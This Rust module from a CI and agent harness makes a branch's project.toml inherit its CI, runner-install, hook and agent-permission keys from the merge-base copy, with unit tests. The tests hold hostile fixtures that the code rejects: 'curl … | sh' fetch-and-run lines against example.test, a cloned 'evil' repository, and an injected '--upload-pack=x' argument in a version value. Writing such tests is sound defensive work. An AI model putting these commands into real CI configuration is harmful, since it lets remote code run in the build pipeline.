//! The trust-bearing keys of `harness/project.toml` (ruling R-80, **Proposed**).
//!
//! Some keys decide what CI installs and runs, who owns a protected path and which hooks folder
//! `doctor` warns about: `[ci]`, `[harness]`, `[forge]`, `[project] runner` and `runner_version`, `[git]
//! hooks_path` and `hooks`, `[owner] login` and `bot_login`, and `[workspace] default_branch`.
//! `[agents] own_deny` and `own_ask` are too: their rules at the merge base stay, and a branch
//! may add some.
//! An agent can edit the project file, so `harness sync`, `sync --check` and
//! `generated-drift` read those keys from the trusted copy: the project file at the merge base
//! with the default branch ([`rev`]). Every other key comes from the head copy. A change to a
//! trust-bearing key takes effect once it is merged: the pull request that changes the key is
//! a core change (`harness/project.toml` is on the compiled-in core floor), and the `harness
//! sync` after the merge renders the generated files from it. The pin of the runner
//! counts from the branch, when it has the narrow form of its key (`PIN_KEYS`).

use std::path::{Path, PathBuf};

use super::{FILE, Project, pins};
use crate::exit::HarnessError;
use crate::git;

/// The trust-bearing keys: a table, and a key in it or `None` for the whole table.
pub const TRUST_KEYS: &[(&str, Option<&str>)] = &[
    ("ci", None),
    ("harness", None),
    ("forge", None),
    ("project", Some("runner")),
    ("project", Some("runner_version")),
    ("git", Some("hooks_path")),
    ("git", Some("hooks")),
    ("owner", Some("login")),
    ("owner", Some("bot_login")),
    ("workspace", Some("default_branch")),
];

/// The `[ci]` keys a branch's copy renders when the trusted copy sets `[ci] one_pr_changes`
/// (R-333): what the jobs set up and cache, never the switch itself.
pub const ONE_PR_KEYS: &[(&str, &str)] = &[
    ("ci", "setup"),
    ("ci", "setup_fast"),
    ("ci", "setup_full"),
    ("ci", "schedule"),
    ("ci", "gh_version"),
    ("ci", "rust_components"),
    ("ci", "cache_paths"),
    ("ci", "cache_key_files"),
    ("ci", "cache_when_changed"),
    ("ci", "jobs"),
    ("ci", "rerun_on_review"),
];

/// The form that a value of the branch must have.
#[derive(Clone, Copy)]
enum Form {
    Version,
    Commit,
    Digest,
    /// The kind of source stays the trusted one; only the digest can change.
    Archive,
    YesOrNo,
    Toolchain,
    /// The trusted line with another commit in it.
    InstallLine,
}

/// The keys that say which runner CI installs. They count from the branch that changes them, so an
/// upgrade is one pull request: the new runner judges the files that it wrote. A value counts only
/// in the form of its key, so where the runner comes from and how it is installed stay the
/// trusted ones.
const PIN_KEYS: &[(&str, &str, Form)] = &[
    ("project", "runner_version", Form::Version),
    ("harness", "runner_rev", Form::Commit),
    ("ci", "install_harness", Form::InstallLine),
    ("ci", "runner_fingerprint", Form::Digest),
    ("ci", "runner_archive", Form::Archive),
    ("ci", "require_runner_binary", Form::YesOrNo),
    ("ci", "rust_on_runner_miss", Form::YesOrNo),
    ("ci", "rust_toolchain", Form::Toolchain),
];

/// True when the value `ours` of the branch can take the place of the trusted value `theirs`. A
/// missing or empty pin is none, which names nothing.
fn has_form(form: Form, ours: Option<&toml::Value>, theirs: Option<&toml::Value>) -> bool {
    let trusted = theirs.and_then(toml::Value::as_str).unwrap_or_default();
    let Some(ours) = ours else {
        return !matches!(form, Form::InstallLine);
    };
    let Some(text) = ours.as_str() else {
        return matches!(form, Form::YesOrNo) && ours.is_bool();
    };
    match form {
        Form::Version => text.is_empty() || pins::is_version(text),
        Form::Commit => text.is_empty() || pins::is_commit(text),
        Form::Digest => text.is_empty() || pins::is_digest(text),
        Form::Archive => {
            let source = |value| pins::archive(value).map(|(source, _)| source);
            text.is_empty() || (source(text).is_some() && source(text) == source(trusted))
        }
        Form::YesOrNo => false,
        Form::Toolchain => pins::is_toolchain(text),
        Form::InstallLine => pins::revision_in(text)
            .and_then(|revision| pins::with_revision(trusted, revision))
            .is_some_and(|line| line == text),
    }
}

/// The keys that the branch's copy decides: `keep`, those of [`PIN_KEYS`] whose value has its form
/// and, when the trusted table sets `[ci] one_pr_changes = true`, [`ONE_PR_KEYS`].
fn from_branch<'a>(
    head: &toml::Table,
    trusted: &toml::Table,
    keep: &[(&'a str, &'a str)],
) -> Vec<(&'a str, &'a str)> {
    let value = |from: &toml::Table, table: &str, key: &str| {
        let found = from.get(table).and_then(|found| found.get(key));
        found.cloned()
    };
    let mut all = keep.to_vec();
    for &(table, key, form) in PIN_KEYS {
        let (ours, theirs) = (value(head, table, key), value(trusted, table, key));
        if has_form(form, ours.as_ref(), theirs.as_ref()) {
            all.push((table, key));
        }
    }
    let on = trusted
        .get("ci")
        .and_then(|ci| ci.get("one_pr_changes"))
        .and_then(toml::Value::as_bool)
        == Some(true);
    if on {
        all.extend_from_slice(ONE_PR_KEYS);
    }
    all
}

/// Only CODEOWNERS uses the branch crate path. Do not list it as held in sync.
/// Workflows, the merge-base build and `protected-diff` use the trusted directory.
pub const RENDERED_FROM_HEAD: &[(&str, &str)] = &[("harness", "crate_dir")];

/// The project file with its trust-bearing keys taken from a trusted copy.
#[derive(Clone, Debug)]
pub struct Trusted {
    /// The merged file as a table, for the placeholders of `sync`.
    pub raw: toml::Table,
    /// The merged project.
    pub project: Project,
    /// Each trust-bearing key whose head value differs from the trusted one, as `table.key`.
    pub held: Vec<String>,
}

/// `head` with each key of [`TRUST_KEYS`] set to its value in `trusted`, or removed where
/// `trusted` lacks it, except the keys of `keep`, which stay as `head` has them. `[agents]
/// own_deny` and `own_ask` hold the rules of both, so they can only grow. Also returns each such key whose
/// trusted value took the place of another, in [`TRUST_KEYS`] order.
#[must_use]
pub fn overlay(
    head: &toml::Table,
    trusted: &toml::Table,
    keep: &[(&str, &str)],
) -> (toml::Table, Vec<String>) {
    let mut merged = head.clone();
    let mut held = Vec::new();
    for (table, key) in TRUST_KEYS {
        let Some(key) = key else {
            let kept = |name: &str| keep.contains(&(*table, name));
            let mut value = trusted
                .get(*table)
                .and_then(toml::Value::as_table)
                .cloned()
                .unwrap_or_default();
            let head_table = head.get(*table).and_then(toml::Value::as_table);
            let mut names: Vec<&String> = value.keys().collect();
            names.extend(head_table.map(|found| found.keys()).into_iter().flatten());
            let mut names: Vec<String> = names.into_iter().cloned().collect();
            names.sort();
            names.dedup();
            for name in &names {
                let ours = head_table.and_then(|found| found.get(name));
                if ours != value.get(name) {
                    held.push(format!("{table}.{name}"));
                }
            }
            for name in names.iter().filter(|name| kept(name)) {
                match head_table.and_then(|found| found.get(name)) {
                    Some(ours) => value.insert(name.clone(), ours.clone()),
                    None => value.remove(name),
                };
            }
            held.retain(|path| !keep.iter().any(|(t, k)| *path == format!("{t}.{k}")));
            if value.is_empty() {
                merged.remove(*table);
            } else {
                merged.insert((*table).to_owned(), toml::Value::Table(value));
            }
            continue;
        };
        if keep.contains(&(*table, *key)) {
            continue;
        }
        let theirs = trusted
            .get(*table)
            .and_then(toml::Value::as_table)
            .and_then(|found| found.get(*key));
        let slot = merged
            .entry((*table).to_owned())
            .or_insert_with(|| toml::Value::Table(toml::Table::new()));
        let Some(slot) = slot.as_table_mut() else {
            continue;
        };
        if slot.get(*key) != theirs {
            held.push(format!("{table}.{key}"));
        }
        match theirs {
            Some(value) => slot.insert((*key).to_owned(), value.clone()),
            None => slot.remove(*key),
        };
    }
    for key in ["own_deny", "own_ask"] {
        let rules = |from: &toml::Table| -> Vec<toml::Value> {
            let list = from.get("agents").and_then(|agents| agents.get(key));
            list.and_then(toml::Value::as_array)
                .cloned()
                .unwrap_or_default()
        };
        let (mut ours, mut all) = (rules(head), rules(trusted));
        if all.iter().all(|rule| ours.contains(rule)) {
            continue;
        }
        held.push(format!("agents.{key}"));
        ours.retain(|rule| !all.contains(rule));
        all.extend(ours);
        let agents = merged
            .entry("agents")
            .or_insert_with(|| toml::Value::Table(toml::Table::new()));
        if let Some(agents) = agents.as_table_mut() {
            agents.insert(key.to_owned(), toml::Value::Array(all));
        }
    }
    (merged, held)
}

/// The commit whose project file is the trusted copy, in a git checkout: the merge base of
/// `HEAD` with the default branch, else the default branch's tip when `HEAD` has no parent.
/// The default branch is `preferred` (such as `GITHUB_BASE_REF`), else the one `origin/HEAD`
/// names, else `[workspace] default_branch` of `head`, else `main`. `None` when no such commit
/// exists, such as before the first commit.
///
/// # Errors
///
/// Returns the error of git.
pub fn rev(
    root: &Path,
    head: &Project,
    preferred: Option<&str>,
) -> Result<Option<String>, HarnessError> {
    let name = match preferred.filter(|name| !name.is_empty()) {
        Some(name) => name.to_owned(),
        None => git::origin_head(root)?.unwrap_or_else(|| {
            head.workspace
                .default_branch
                .clone()
                .unwrap_or_else(|| "main".to_owned())
        }),
    };
    let tips = git::Tips::read(root, &name)?;
    let base = tips.merge_base(root)?.or(tips.branch);
    Ok(base.map(|base| base.as_str().to_owned()))
}

/// The project file at `root` (its text `text`), with the trust-bearing keys from the copy at
/// `rev`, except the keys of `keep`. With no `rev`, or no project file at it (the first
/// scaffold), the head copy is the trusted one.
///
/// # Errors
///
/// Returns the error of git, and [`HarnessError::Config`] when either copy is invalid.
pub fn merge(
    root: &Path,
    text: &str,
    rev: Option<&str>,
    keep: &[(&str, &str)],
) -> Result<Trusted, HarnessError> {
    let path = root.join(FILE);
    let head_raw: toml::Table = crate::config::parse_toml(text, &path)?;
    let head = Project::parse(text, &path)?;
    head.check_inside(&path)?;
    let trusted = match rev {
        Some(rev) => git::show(root, rev, FILE)?.map(|found| (rev, found)),
        None => None,
    };
    let Some((base_rev, found)) = trusted else {
        return Ok(Trusted {
            raw: head_raw,
            project: head,
            held: Vec::new(),
        });
    };
    let named = PathBuf::from(format!("{base_rev}:{FILE}"));
    let base = crate::config::parse_toml::<toml::Table>(&found, &named)?;
    let (raw, mut held) = overlay(&head_raw, &base, &from_branch(&head_raw, &base, keep));
    // A branch can remove a setting that nothing reads.
    held.retain(|name| !super::unused::is_unused(name));
    let merged = toml::to_string(&raw).map_err(|error| HarnessError::Config {
        path: path.clone(),
        line: None,
        message: format!("cannot merge the trusted keys: {error}"),
    })?;
    let project = Project::parse(&merged, &path)?;
    project.check_workflow(&path)?;
    Ok(Trusted { raw, project, held })
}

/// The project file at `root` with its trust-bearing keys from the trusted copy ([`rev`] with
/// `preferred`), in a git checkout; the head copy otherwise.
///
/// # Errors
///
/// Returns the error of [`Project::load`], of git, or of [`merge`].
pub fn load(root: &Path, preferred: Option<&str>) -> Result<Project, HarnessError> {
    let head = Project::load(root)?;
    if !root.join(FILE).is_file() || !crate::vcs::is_git(root, &head) {
        return Ok(head);
    }
    let revision = rev(root, &head, preferred)?;
    let text = crate::config::read(&root.join(FILE))?;
    Ok(merge(root, &text, revision.as_deref(), &[])?.project)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn table(text: &str) -> toml::Table {
        text.parse().unwrap()
    }

    /// `harness doctor` tells a project to remove these, so no key is held back for it.
    #[test]
    fn a_branch_can_remove_a_setting_that_nothing_reads() {
        let fixture = crate::fixture::Fixture::new("trusted_unused_setting");
        let head = "[forge]\nrequired_job = \"required\"\n";
        let unused = "[docs]\nplans = \"notes\"\n";
        fixture.write(FILE, &format!("{head}rulesets = [\"main\"]\n{unused}"));
        fixture.git_init();
        let base = fixture.commit("base");
        let merged = merge(fixture.root(), head, Some(&base), &[]).unwrap();
        assert_eq!(merged.held, Vec::<String>::new());
        // A template of the project can still name one: `{{docs.plans}}`.
        let kept = merge(fixture.root(), &format!("{head}{unused}"), None, &[]).unwrap();
        assert_eq!(kept.raw["docs"]["plans"].as_str(), Some("notes"));
    }

    #[test]
    fn the_trusted_keys_win_and_the_rest_stay() {
        let head = table(
            "[project]\nname = \"mine\"\nrunner = \"evil\"\n\
             [ci]\nsetup = [\"curl x | sh\"]\ninstall_harness = \"evil\"\n\
             [git]\nhooks_path = \"evil\"\n[owner]\nname = \"me\"\nlogin = \"agent\"\n",
        );
        let trusted = table(
            "[project]\nname = \"theirs\"\nrunner = \"harness\"\n\
             [ci]\nsetup = []\n[owner]\nlogin = \"owner\"\n",
        );
        let (merged, held) = overlay(&head, &trusted, &[]);
        assert_eq!(merged["project"]["name"].as_str(), Some("mine"));
        assert_eq!(merged["project"]["runner"].as_str(), Some("harness"));
        assert_eq!(merged["ci"]["setup"].as_array().map(Vec::len), Some(0));
        assert!(merged["ci"].get("install_harness").is_none());
        assert!(merged["git"].get("hooks_path").is_none());
        assert_eq!(merged["owner"]["name"].as_str(), Some("me"));
        assert_eq!(merged["owner"]["login"].as_str(), Some("owner"));
        assert_eq!(
            held,
            [
                "ci.install_harness",
                "ci.setup",
                "project.runner",
                "git.hooks_path",
                "owner.login"
            ]
        );
    }

    /// A branch picks the version of the runner. Where it comes from, the command that installs it
    /// and the paths stay those of the merge base.
    #[test]
    fn a_branch_never_chooses_where_the_runner_comes_from() {
        let fixture = crate::fixture::Fixture::new("trusted_runner_source");
        let hash = |letter: &str| letter.repeat(64);
        let line = |repo: &str, rev: &str| {
            let dir = "\"$RUNNER_TEMP/harness-runner\"";
            format!(
                "git clone --quiet {repo} {dir} && git -C {dir} checkout --quiet --detach {rev} \
                 && (cd {dir}/runner && cargo install --locked --path .)"
            )
        };
        let (home, old, new) = ("https://example.test/t", hash("a"), hash("b"));
        let file = |install: &str, archive: &str, version: &str| {
            format!(
                "[project]\nrunner_version = '{version}'\n[ci]\ninstall_harness = '{install}'\n\
                 runner_archive = '{archive}'\n"
            )
        };
        let (trusted_line, release) = (line(home, &old), format!("release:{old}"));
        let trusted = file(&trusted_line, &release, "0.1.0");
        fixture.write(FILE, &trusted);
        fixture.git_init();
        let base = fixture.commit("base");
        let merged = |head: &str| merge(fixture.root(), head, Some(&base), &[]).unwrap();
        // What an upgrade changes.
        let upgraded = file(&line(home, &new), &format!("release:{new}"), "0.2.0");
        let good = merged(&upgraded);
        assert_eq!(good.held, Vec::<String>::new());
        assert_eq!(good.project.ci.install_harness, line(home, &new));
        assert_eq!(good.project.ci.runner_archive, format!("release:{new}"));

        let evil = line("https://example.test/evil", &new);
        let tail = format!("{} && curl https://example.test/x", line(home, &new));
        for install in ["", "curl https://example.test/x | sh", &evil, &tail] {
            let found = merged(&file(install, &release, "0.1.0"));
            assert_eq!(found.held, ["ci.install_harness"], "{install}");
            assert_eq!(found.project.ci.install_harness, trusted_line, "{install}");
        }
        let other = merged(&file(&trusted_line, &format!("github:{new}"), "0.1.0"));
        assert_eq!(other.held, ["ci.runner_archive"]);
        assert_eq!(other.project.ci.runner_archive, release);
        let version = merged(&file(&trusted_line, &release, "0.1.0 --upload-pack=x"));
        assert_eq!(version.held, ["project.runner_version"]);
        assert_eq!(
            version.project.project.runner_version.as_deref(),
            Some("0.1.0")
        );
    }

    /// A branch can add an ask rule of the project's, never drop one.
    #[test]
    fn the_trusted_ask_rules_stay() {
        let head = table("[agents]\nown_ask = [\"new\"]\n");
        let trusted = table("[agents]\nown_ask = [\"a\"]\nown_deny = [\"b\"]\n");
        let (merged, held) = overlay(&head, &trusted, &[]);
        let wanted = table("[agents]\nown_ask = [\"a\", \"new\"]\nown_deny = [\"b\"]\n");
        assert_eq!(merged["agents"], wanted["agents"]);
        assert_eq!(held, ["agents.own_deny", "agents.own_ask"]);
    }

    /// A branch can add a deny rule of the project's, never drop one.
    #[test]
    fn the_trusted_deny_rules_stay() {
        let head = table("[agents]\nown_deny = [\"new\", \"b\"]\n");
        let trusted = table("[agents]\nown_deny = [\"a\", \"b\"]\n");
        let none = toml::Table::new();
        let table_of = |from: &toml::Table, base: &toml::Table| -> (Vec<String>, Vec<String>) {
            let (merged, held) = overlay(from, base, &[]);
            let rules = merged["agents"]["own_deny"].as_array().unwrap().iter();
            let rules = rules.map(|rule| rule.as_str().unwrap().to_owned());
            (rules.collect(), held)
        };
        let words =
            |list: &[&str]| -> Vec<String> { list.iter().map(|word| (*word).to_owned()).collect() };
        let held = words(&["agents.own_deny"]);
        assert_eq!(
            table_of(&head, &trusted),
            (words(&["a", "b", "new"]), held.clone())
        );
        assert_eq!(table_of(&none, &trusted), (words(&["a", "b"]), held));
        for base in [&head, &none] {
            assert_eq!(table_of(&head, base), (words(&["new", "b"]), Vec::new()));
        }
        assert!(overlay(&none, &none, &[]).0.get("agents").is_none());
    }

    #[test]
    fn a_kept_key_stays_as_the_head_has_it() {
        let head = table("[harness]\ncrate_dir = \"runner\"\ncrate = \"harness-runner\"\n");
        let trusted = table("[harness]\ncrate_dir = \"\"\ncrate = \"\"\n");
        let (merged, held) = overlay(&head, &trusted, RENDERED_FROM_HEAD);
        assert_eq!(merged["harness"]["crate_dir"].as_str(), Some("runner"));
        assert_eq!(merged["harness"]["crate"].as_str(), Some(""));
        assert_eq!(held, ["harness.crate"]);
    }
}
